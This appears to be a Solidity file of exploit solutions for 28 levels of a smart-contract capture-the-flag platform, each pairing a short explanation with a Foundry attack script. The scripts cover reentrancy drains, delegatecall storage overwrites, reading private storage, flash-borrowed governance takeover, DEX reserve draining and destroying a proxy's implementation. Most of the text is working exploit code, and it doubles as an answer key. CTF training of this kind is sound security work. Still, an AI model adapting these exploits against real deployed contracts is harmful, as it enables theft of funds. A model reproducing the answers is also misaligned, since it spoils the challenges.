// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

/*
 * SCH CTF Arena - Exploit Solutions
 * These snippets follow the platform-provided Exploit.s.sol format.
 */

// ==================================================
// 1. FALLBACK
// ==================================================

/*
Exploit logic:
1. Contribute 1 wei to satisfy the contribution requirement.
2. Send ETH directly to trigger receive() and become owner.
3. Call withdraw() to withdraw the contract's ETH.

Platform exploit snippet:

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    fallbackInstance.contribute{value: 1 wei}();

    (bool success,) = address(fallbackInstance).call{value: 1 wei}("");
    require(success, "ETH transfer failed");

    fallbackInstance.withdraw();

    vm.stopBroadcast();
}
*/

// ==================================================
// 2. FALLOUT
// ==================================================

/*
Exploit logic:
The intended constructor is misspelled as Fal1out instead of Fallout.
Consequently, it becomes a public function that anyone can call to overwrite
the owner address. Calling it from PLAYER_ADDRESS makes the caller the owner.

Platform exploit snippet:

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    falloutInstance.Fal1out{value: 1 wei}();
    
    vm.stopBroadcast();
}
*/

// ==================================================
// 3. COIN FLIP
// ==================================================

/*
Exploit logic:
The contract uses the previous block hash to determine the coin-flip outcome.
Since block hashes are publicly accessible, we can reproduce the same calculation
and submit the correct guess.

Platform exploit snippet:

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    uint256 FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;
    uint256 blockValue = uint256(blockhash(block.number - 1));
    uint256 coinFlip = blockValue / FACTOR;
    bool side = coinFlip == 1 ? true : false;
    coinflipInstance.flip(side);

    vm.stopBroadcast();
}
*/

// ==================================================
// 4. TELEPHONE
// ==================================================

/*
Exploit logic:
The contract checks tx.origin != msg.sender before changing ownership.
We deploy a helper contract and call changeOwner() through it.
tx.origin remains PLAYER_ADDRESS, while msg.sender becomes HelperContract.
This satisfies the condition and allows us to set PLAYER_ADDRESS as owner.

Platform exploit snippet:

contract HelperContract {
   
    Telephone telephoneInstance;
    
    constructor(Telephone  _telephoneInstance){
        telephoneInstance = Telephone(_telephoneInstance);
    }
    
    function changeOwner(address user) external {
        telephoneInstance.changeOwner(user);
    }
    
}

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    HelperContract helper = new HelperContract(telephoneInstance);
    helper.changeOwner(PLAYER_ADDRESS);

    vm.stopBroadcast();
}
*/

// ==================================================
// 5. TOKEN
// ==================================================

/*
Exploit logic:
The contract uses Solidity 0.6.0, which does not automatically check
arithmetic underflow. Transferring one more token than our balance causes
the subtraction to wrap around to a very large uint256 value.
The require condition therefore passes, allowing our balance to underflow
and become extremely large.

Platform exploit snippet:

function run() external {

    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    uint256 balance = tokenInstance.balanceOf(PLAYER_ADDRESS);
    tokenInstance.transfer(address(0), balance + 1);

    vm.stopBroadcast();
}
*/

// ==================================================
// 6. DELEGATION
// ==================================================

/*
Exploit logic:
The Delegation contract forwards unknown function calls to Delegate using
delegatecall. We call pwn() through Delegation, triggering its fallback.
Since delegatecall executes using the caller's storage context, the owner
variable in Delegation is updated to PLAYER_ADDRESS.

Platform exploit snippet:

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    address(delegationInstance).call(abi.encodeWithSignature("pwn()"));

    vm.stopBroadcast();
}
*/

// ==================================================
// 7. FORCE
// ==================================================

/*
Exploit logic:
The Force contract has no payable functions or receive/fallback function.
We deploy a helper contract with ETH and use selfdestruct() to forcefully
transfer its balance to the Force contract.
This increases the Force contract's ETH balance without requiring it
to execute any function.

Platform exploit snippet:

contract HelperContract {
    constructor() payable {}

    function sendETH(address payable recipient) public {
        selfdestruct(recipient);
    }
}

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    HelperContract helper = new HelperContract{value: 1 ether}();

    helper.sendETH(payable(address(forceInstance)));

    vm.stopBroadcast();
}
*/

// ==================================================
// 8. VAULT
// ==================================================

/*
Exploit logic:
The password is declared private, but private variables are still stored
on-chain and can be read directly from storage. Since locked occupies slot 0,
the password is stored in slot 1. We use vm.load() to retrieve the password
and pass it to unlock(), setting locked to false.

Platform exploit snippet:

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    bytes32 password = vm.load(address(vaultInstance), bytes32(uint256(1)));
    vaultInstance.unlock(password);

    vm.stopBroadcast();
}
*/

// ==================================================
// 9. KING
// ==================================================

/*
Exploit logic:
We deploy a helper contract and make it the new king by sending ETH equal
to the current prize. The helper's receive() function is designed to always revert.
When another user attempts to become king, the King contract uses transfer()
to pay the previous king. Since the helper rejects ETH, the transfer fails
and the entire transaction reverts, preventing further king changes.

Platform exploit snippet:

contract HelperContract {

    address public target;

    constructor(address _target) {
        target = _target;
    }

    function becomeKing() external payable {
        payable(target).call{value: msg.value}("");
    }

    receive() external payable {
        revert();
    }
}

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    HelperContract helper = new HelperContract(address(kingInstance));
    uint256 amount = kingInstance.prize();
    helper.becomeKing{value: amount}();

    vm.stopBroadcast();
}
*/

// ==================================================
// 10. RE-ENTRANCY
// ==================================================

/*
Exploit logic:
The contract updates the user's balance after sending ETH, allowing
repeated withdrawals before the balance is reduced. We deploy a helper
contract and donate ETH on its behalf. Its receive() function calls
withdraw() again whenever the target has enough ETH. This re-enters the
withdraw() function repeatedly and drains the contract's balance.

Platform exploit snippet:

contract HelperContract {

    Reentrance public target;
    uint256 public amount;
    
    constructor(Reentrance _target) public {
        target = _target;
    }
    
    function donate() external payable{
        amount = msg.value;
        target.donate{value: msg.value}(address(this));
    }
    
    function withdraw() external{
        target.withdraw(amount);
    }
    
    receive() external payable{
        if (address(target).balance >= amount) {
            target.withdraw(amount);
        }
    } 
}

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    HelperContract helper = new HelperContract(reentranceInstance);
    helper.donate{value: 0.001 ether}();
    helper.withdraw();

    vm.stopBroadcast();
}
*/

// ==================================================
// 11. HOSTILE TAKEOVER
// ==================================================

/*
Exploit logic:
We use CivicCustody.checkout() to temporarily borrow all tokens held by
the custody contract. During its callback, our helper creates a governance
proposal. The snapshot records our temporarily increased token balance
as voting power, allowing us to satisfy the quorum requirement and
execute the proposal immediately. We request the entire ETH balance
of CivicVault and then return the borrowed tokens to CivicCustody.

Platform exploit snippet:

contract TakeoverHelper {

    CivicCouncil public civicCouncil;
    CivicCustody public custody;
    CivicToken public token;
    CivicVault public vault;
    uint256 public amount;
    address public player;
    
    constructor(CivicCouncil _civicCouncil, address _player) public{
        civicCouncil = _civicCouncil;
        token = CivicToken(civicCouncil.token());
        custody = CivicCustody(civicCouncil.custody());
        vault = CivicVault (civicCouncil.vault());
        player = _player;
    }
    
    function attack() external{
        amount = token.balanceOf(address(custody));
        custody.checkout(amount);
    }
    
    function receiveCustody(uint256 amount) external{
        uint256 vaultETH = address(vault).balance;
        uint256 proposalId = civicCouncil.propose(payable(player), vaultETH);
        civicCouncil.execute(proposalId); 
        token.transfer(address(custody), amount);       
    } 
}

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    TakeoverHelper helper = new TakeoverHelper(civicCouncilInstance, PLAYER_ADDRESS);
    helper.attack();

    vm.stopBroadcast();
}
*/

// ==================================================
// 12. ELEVATOR
// ==================================================

/*
Exploit logic:
The Elevator contract calls isLastFloor() twice without verifying that
both calls return the same result. We deploy a helper contract that returns
false on the first call and true on the second call. This allows the floor
to be updated and top to become true.

Platform exploit snippet:

contract HelperContract {

    Elevator public elevator;
    
    constructor(Elevator _elevator) public{
        elevator = _elevator;
    }
    
    function attack(uint256 floor) external{
        elevator.goTo(floor);
    }
    
    function isLastFloor(uint256 floor) external returns (bool){
        return elevator.floor() == floor;
    }
}

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    HelperContract helper = new HelperContract(elevatorInstance);
    helper.attack(10);
    
    vm.stopBroadcast();
}
*/

// ==================================================
// 13. PRIVACY
// ==================================================

/*
Exploit logic:
We inspect the contract's storage layout and identify that data[2] is stored
in slot 5. Although the data array is private, its contents can still be read
directly from blockchain storage. We retrieve slot 5 using vm.load(), convert
the value to bytes16, and pass it to unlock() to set locked to false.

Platform exploit snippet:

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    bytes32 value = vm.load(address(privacyInstance),bytes32(uint256(5)));
    bytes16 key = bytes16(value);
    privacyInstance.unlock(key);

    vm.stopBroadcast();
}
*/

// ==================================================
// 14. GATEKEEPER ONE
// ==================================================

/*
Exploit logic:
We deploy a helper contract to satisfy gateOne because msg.sender differs
from tx.origin. We construct a gate key that satisfies gateThree using the
lower 16 bits of tx.origin. For gateTwo, we iterate through different gas
amounts until gasleft() is divisible by 8191. Once all three gates pass,
the entrant is set to tx.origin.

Platform exploit snippet:

contract HelperContract {
    GatekeeperOne public gateKeeper;

    constructor(GatekeeperOne _gateKeeper) public {
        gateKeeper = _gateKeeper;
    }

    function attack() external {
        bytes8 key = bytes8(
            (uint64(0x12345678) << 32) |
            uint64(uint16(uint160(tx.origin)))
        );

        for (uint256 i = 0; i < 8191; i++) {
            address(gateKeeper).call{
                gas: 8191 * 3 + i
            }(
                abi.encodeWithSignature("enter(bytes8)", key)
            );
        }
    }
}

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    HelperContract helper = new HelperContract(gateKeeperInstance);
    helper.attack();

    vm.stopBroadcast();
}
*/

// ==================================================
// 15. GATEKEEPER TWO
// ==================================================

/*
Exploit logic:
We deploy a helper contract and call enter() from its constructor.
During construction, the helper contract has no deployed runtime bytecode,
so extcodesize(caller()) returns 0 and gate two passes.
We calculate the gate key using the helper contract's address and XOR it
with the maximum uint64 value to satisfy gate three. Gate one passes because
msg.sender is the helper contract while tx.origin is the player.

Platform exploit snippet:

contract HelperContract {

    constructor(GatekeeperTwo gatekeeperTwo){
        uint64 a = uint64(
            bytes8(keccak256(abi.encodePacked(address(this))))
        );
        bytes8 gateKey = bytes8(a ^ type(uint64).max);
        gatekeeperTwo.enter(gateKey);
    }
}

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    HelperContract helper = new HelperContract(gatekeeperTwoInstance);

    vm.stopBroadcast();
}
*/

// ==================================================
// 16. NAUGHT COIN
// ==================================================

/*
Exploit logic:
The transfer() function has a timelock restriction, but transferFrom()
does not. We approve the helper contract to spend all our tokens and
then use transferFrom() through the helper to move them into its address.
This bypasses the timelock restriction and transfers all player tokens
before the lock expires.

Platform exploit snippet:

contract HelperContract {

    NaughtCoin naughtCoin;
    
    constructor(NaughtCoin _naughtCoin) public{
        naughtCoin = _naughtCoin;
    }
    
    function receiveToken(uint256 amount) external{
        naughtCoin.transferFrom(msg.sender, address(this), amount);
    }
}

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    HelperContract helper = new HelperContract(naughtCoinInstance);
    
    uint256 amount = naughtCoinInstance.totalSupply();
    naughtCoinInstance.approve(address(helper), amount);
    helper.receiveToken(amount);

    vm.stopBroadcast();
}
*/

// ==================================================
// 17. PRESERVATION
// ==================================================

/*
Exploit logic:
The Preservation contract uses delegatecall to execute the library's
setTime() function, which modifies Preservation's own storage.
We deploy a helper contract with a matching storage layout. In the first
call, we overwrite timeZone1Library (slot 0) with the helper's address.
In the second call, our helper's setTime() function executes through
delegatecall and overwrites owner (slot 2) with the player's address.

Platform exploit snippet:

contract HelperContract {

    address public timeZone1Library;
    address public timeZone2Library;
    address public owner;
    
    address public player;
    constructor() public {
        player = msg.sender;
    }
    
    function setTime(uint256 time) external {
        owner = address(uint160(time));
    }
}

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    HelperContract helper = new HelperContract();
    
    preservationInstance.setFirstTime(uint256(uint160(address(helper))));
    preservationInstance.setFirstTime(uint256(uint160(helper.player())));

    vm.stopBroadcast();
}
*/

// ==================================================
// 18. RECOVERY
// ==================================================

/*
Exploit logic:
Recovery deploys a SimpleToken contract but does not store its address.
We calculate the token address using the CREATE address formula, based
on the Recovery contract's address and its deployment nonce.
Since the player is the owner of the generated token, we call destroy()
and send the ETH held by the token to the player's address.

Platform exploit snippet:

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

        address tokenAddress= address(uint160(uint256(keccak256(
            abi.encodePacked(bytes1(0xd6), bytes1(0x94), address(recoveryInstance), bytes1(uint8(1)))
        ))));
        SimpleToken token = SimpleToken(tokenAddress);
        token.destroy(payable(token.owner()));
    
    vm.stopBroadcast();
}
*/

// ==================================================
// 19. MAGIC NUMBER
// ==================================================

/*
Exploit logic:
We deploy a solver contract using raw EVM bytecode instead of Solidity.
The creation bytecode copies the last 10 bytes (runtime bytecode) into
memory and returns them as the deployed contract's code.
The runtime bytecode stores 42 in memory and returns 32 bytes, satisfying
the uint256 return requirement while keeping the runtime code within the
10-byte limit. Finally, we register the deployed solver using setSolver().

Platform exploit snippet:

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    bytes memory creationCode = hex"600a600c600039600a6000f3602a60005260206000f3";
    address solver;
    assembly {
        solver := create(0, add(creationCode, 0x20), mload(creationCode))
    }
    magicNumberInstance.setSolver(solver);

    vm.stopBroadcast();
}
*/

// ==================================================
// 20. ALIEN CODEX
// ==================================================

/*
Exploit logic:
We first call makeContact() to enable access to the codex functions.
Then retract() decreases the array length from zero, causing an integer
underflow and setting its length to the maximum uint256 value.
We calculate the starting storage slot of the codex array using keccak256
and derive an index that wraps around to storage slot 0, where owner is stored.
Finally, we use revise() to write the player's address into that slot,
overwriting the original owner.

Platform exploit snippet:

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    alienCodexInstance.retract();

    uint256 arrayStart = uint256(keccak256(abi.encode(uint256(1))));
    uint256 index = uint256(0) - arrayStart;

    address playerAddress = vm.addr(PLAYER_PRIVATE_KEY);
    bytes32 player = bytes32(uint256(uint160(playerAddress)));

    alienCodexInstance.revise(index, player);

    vm.stopBroadcast();
}
*/

// ==================================================
// 21. DENIAL
// ==================================================

/*
Exploit logic:
We deploy a helper contract whose receive() function contains an infinite
loop. We register it as the withdrawal partner.
When Denial calls the partner during withdraw(), the helper consumes
the available gas until the call runs out of gas. Since the remaining
gas is insufficient to complete the owner's payment, the withdrawal
transaction reverts.
This prevents the owner from successfully withdrawing ETH.

Platform exploit snippet:

contract HelperContract {

    receive() external payable {
        while (true) {
        }
    }
}

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    HelperContract helper = new HelperContract();
    
    denialInstance.setWithdrawPartner(address(helper));

    vm.stopBroadcast();
}
*/

// ==================================================
// 22. SHOP
// ==================================================

/*
Exploit logic:
The Shop contract calls the buyer's price() function twice.
Our helper returns the original price (100) during the first call,
so the purchase condition passes.
The Shop then sets isSold to true. During the second call, our helper
detects this state change and returns 0, causing the Shop to update
the final price to zero.

Platform exploit snippet:

contract HelperContract {

    Shop public shop;
    
    constructor(Shop _shop) public{
        shop = _shop;
    }
    
    function price() external view returns (uint256){
        if(!shop.isSold()){
            return shop.price();
        }else{
            return 0; 
        }    
    }
    
    function attack() external{
        shop.buy();
    }
}

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    HelperContract helper = new HelperContract(shopInstance);
    helper.attack();

    vm.stopBroadcast();
}
*/

// ==================================================
// 23. DEX
// ==================================================

/*
Exploit logic:
The DEX calculates swap amounts using the ratio of its token reserves.
By repeatedly swapping between token1 and token2, we manipulate this
reserve ratio to receive increasingly large amounts of the opposite token.
We dynamically read the player's balances and DEX reserves after each
swap and use the available balance to continue swapping until one of
the DEX's token reserves reaches zero.

Platform exploit snippet:

function run() external {
    vm.startBroadcast(PLAYER_PRIVATE_KEY);

    address token1 = dexInstance.token1();
    address token2 = dexInstance.token2();

    address player = vm.addr(PLAYER_PRIVATE_KEY);

    IERC20Like(token1).approve(address(dexInstance), type(uint256).max);
    IERC20Like(token2).approve(address(dexInstance), type(uint256).max);

    while (
        IERC20Like(token1).balanceOf(address(dexInstance)) > 0 &&
        IERC20Like(token2).balanceOf(address(dexInstance)) > 0
    ) {
        uint256 balance1 = IERC20Like(token1).balanceOf(player);
        uint256 reserve1 = IERC20Like(token1).balanceOf(address(dexInstance));

        if (balance1 > 0) {
            uint256 amount = balance1 < reserve1 ? balance1 : reserve1;
            dexInstance.swap(token1, token2, amount);
        }

        uint256 balance2 = IERC20Like(token2).balanceOf(player);
        uint256 reserve2 = IERC20Like(token2).balanceOf(address(dexInstance));

        if (balance2 > 0 && reserve2 > 0) {
            uint256 amount = balance2 < reserve2 ? balance2 : reserve2;
            dexInstance.swap(token2, token1, amount);
        }
    }

    vm.stopBroadcast();
}
*/

// ==================================================
// 24. DEX TWO
// ==================================================

/*
Exploit logic:
DexTwo does not validate whether the input token is one of its listed tokens.
Deploy a fake token with a balance of 1 at the DEX and 3 at the player address.
Its manipulated balance makes the swap formula return the entire reserve of
either listed token. Swap 1 fake token for token1, then 2 fake tokens for
token2, draining both reserves.

Platform exploit snippet:

contract HelperContract { 

    mapping(address => uint256) public balanceOf;

    constructor(address dex, address player) {
        balanceOf[dex] = 1;
        balanceOf[player] = 3;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

function run() external { 
    vm.startBroadcast(PLAYER_PRIVATE_KEY); 

    HelperContract helper = new HelperContract(address(dexTwoInstance), PLAYER_ADDRESS);
    address token1 = dexTwoInstance.token1();
    address token2 = dexTwoInstance.token2();
    
    dexTwoInstance.swap(address(helper), token1, 1);
    dexTwoInstance.swap(address(helper), token2, 2);
    
    vm.stopBroadcast(); 
}
*/

// ==================================================
// 25. PUZZLE WALLET
// ==================================================

/*
Exploit logic:
1. Call proposeNewAdmin() on the proxy to overwrite slot 0, which is also
   the wallet's owner slot. This makes the player the wallet owner.
2. Add the player to the whitelist.
3. Use nested multicall() to bypass the single-deposit restriction.
   Each nested call has its own local deposited variable, allowing the
   same msg.value to be credited twice.
4. Withdraw the actual ETH from the proxy using the inflated internal balance.
5. Call setMaxBalance() with the player's address. Since slot 1 is shared
   with the proxy's admin variable, this makes the player the proxy admin.

Platform exploit snippet:

function run() external { 
    vm.startBroadcast(PLAYER_PRIVATE_KEY); 

    address(puzzleWalletInstance).call(abi.encodeWithSignature("proposeNewAdmin(address)",PLAYER_ADDRESS));
    
    puzzleWalletInstance.addToWhitelist(PLAYER_ADDRESS);

    bytes[] memory depositData = new bytes[](1);

    depositData[0] = abi.encodeWithSelector(puzzleWalletInstance.deposit.selector);

    bytes[] memory multicallData = new bytes[](2);

    multicallData[0] = abi.encodeWithSelector(puzzleWalletInstance.deposit.selector);

    multicallData[1] = abi.encodeWithSelector(puzzleWalletInstance.multicall.selector, depositData);

    puzzleWalletInstance.multicall{value: 0.001 ether}(multicallData);

    uint256 amountToWithdraw = address(puzzleWalletInstance).balance;
    
    puzzleWalletInstance.execute(PLAYER_ADDRESS, amountToWithdraw, "");

    puzzleWalletInstance.setMaxBalance(uint256(uint160(PLAYER_ADDRESS)));
    
    vm.stopBroadcast(); 
}
*/

// ==================================================
// 26. MOTORBIKE
// ==================================================

/*
Exploit logic:
1. Read the Engine address from the Motorbike proxy's EIP-1967 implementation slot.
2. Call initialize() directly on Engine. Its own storage is uninitialized,
   allowing the player to become the upgrader.
3. Deploy a contract whose runtime bytecode executes SELFDESTRUCT.
4. Call upgradeToAndCall() directly on Engine, passing the killer contract
   and non-empty calldata.
5. Engine delegatecalls the killer, causing SELFDESTRUCT to execute in
   Engine's context and destroy its code under pre-Cancun EVM behavior.
   The proxy still points to Engine, but Engine can no longer execute.

Platform exploit snippet:

function run() external { 
    vm.startBroadcast(PLAYER_PRIVATE_KEY); 
    
    bytes32 IMPLEMENTATION_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;

    address engine = address(uint160(uint256(vm.load(address(motorbikeInstance), IMPLEMENTATION_SLOT))));

   engine.call(abi.encodeWithSignature("initialize()"));
   
   bytes memory initCode = hex"6016600c60003960166000f3730000000000000000000000000000000000000000ff"; 
   address killer;
    assembly {
        killer := create(0, add(initCode, 0x20), mload(initCode))
    }

   engine.call(abi.encodeWithSignature("upgradeToAndCall(address,bytes)", killer, hex"00"));
    
    vm.stopBroadcast(); 
}
*/

// ==================================================
// 27. DOUBLE ENTRY POINT
// ==================================================

/*
Exploit logic:
1. Deploy a custom DetectionBot contract that implements the handleTransaction() function expected by Forta.
2. Retrieve the CryptoVault and Forta addresses from the deployed DoubleEntryPoint instance.
3. Register the detection bot using Forta.setDetectionBot().
4. When DoubleEntryPoint.delegateTransfer() calls Forta.notify(), the detection bot receives the encoded transaction calldata.
5. Decode the calldata to extract the sender argument. If the sender matches the CryptoVault address, call Forta.raiseAlert(user).
6. Raising an alert increments botRaisedAlerts, causing the final alert check in delegateTransfer() to fail and revert the transfer.

Platform exploit snippet:

contract DetectionBot { 

    address private cryptoVault;
    Forta private forta;

    constructor(address vault, address forta_) {
        cryptoVault = vault;
        forta = Forta(forta_);
    }

    function handleTransaction(address user, bytes calldata msgData) external {
        (, , address sender) = abi.decode(msgData[4:], (address, uint256, address));
        if (sender == cryptoVault) {
            forta.raiseAlert(user);
        }
    }
}
function run() external { 
    vm.startBroadcast(PLAYER_PRIVATE_KEY); 

    DetectionBot bot = new DetectionBot(
        doubleEntryPointInstance.cryptoVault(),
        address(doubleEntryPointInstance.forta())
    );

    doubleEntryPointInstance.forta().setDetectionBot(address(bot));
    
    vm.stopBroadcast(); 
}
*/

// ==================================================
// 28. GOOD SAMARITAN
// ==================================================

/*
Exploit logic:
1. Deploy a HelperContract that stores the GoodSamaritan instance, Coin contract address and player's address.
2. Call requestDonation() from the helper contract so that the helper becomes the donation recipient.
3. Implement the notify() callback in the helper contract, which gets called when the Coin contract transfers tokens to a contract address.
4. When the helper receives the normal 10-coin donation, deliberately revert with a custom NotEnoughBalance() error.
5. Since the custom error has the same selector as Wallet.NotEnoughBalance(), GoodSamaritan incorrectly interprets it as the wallet's insufficient-balance error.
6. The catch block calls Wallet.transferRemainder(), transferring the entire remaining wallet balance to the helper.
7. Transfer all coins held by the helper to PLAYER_ADDRESS.

Platform exploit snippet:

contract HelperContract { 

    GoodSamaritan public goodSamaritan;
    Coin public coin;
    address public player;

    error NotEnoughBalance();

    constructor(address instance, address player_) {
        goodSamaritan = GoodSamaritan(instance);
        coin = goodSamaritan.coin();
        player = player_;
    }

    function attack() external {
        goodSamaritan.requestDonation();

        uint256 balance = coin.balances(address(this));
        coin.transfer(player, balance);
    }

    function notify(uint256 amount) external {
        if (amount <= 10) {
            revert NotEnoughBalance();
        }
    }
}
function run() external { 
    vm.startBroadcast(PLAYER_PRIVATE_KEY); 

    HelperContract helper = new HelperContract(
        address(goodSamaritanInstance),
        PLAYER_ADDRESS
    );

    helper.attack();
    vm.stopBroadcast(); 
}
*/